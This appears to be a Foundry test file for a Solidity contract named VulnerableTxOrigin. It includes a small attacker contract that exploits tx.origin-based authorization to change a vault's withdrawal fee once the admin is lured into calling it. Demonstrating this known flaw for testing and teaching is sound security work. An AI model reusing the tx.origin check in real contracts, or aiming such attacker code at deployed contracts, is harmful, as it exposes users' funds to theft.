pragma solidity ^0.8.20;

import "forge-std/Test.sol";
import "../src/VulnerableTxOrigin.sol";

contract TxOriginAttacker {
    VulnerableTxOrigin public target;

    constructor(VulnerableTxOrigin _target) {
        target = _target;
    }

    function attack() external {
        target.setWithdrawalFee(1000);
    }
}

contract VulnerableTxOriginTest is Test {
    VulnerableTxOrigin vault;
    TxOriginAttacker attacker;

    address admin = address(0x1);

    function setUp() public {
        vm.prank(admin);
        vault = new VulnerableTxOrigin();

        attacker = new TxOriginAttacker(vault);
    }

    function test_TxOriginAuthorizationBypass() public {
        assertEq(vault.owner(), admin);
        assertEq(vault.withdrawalFeeBps(), 0);

        vm.prank(admin, admin);
        attacker.attack();

        assertEq(vault.withdrawalFeeBps(), 1000);
    }
}
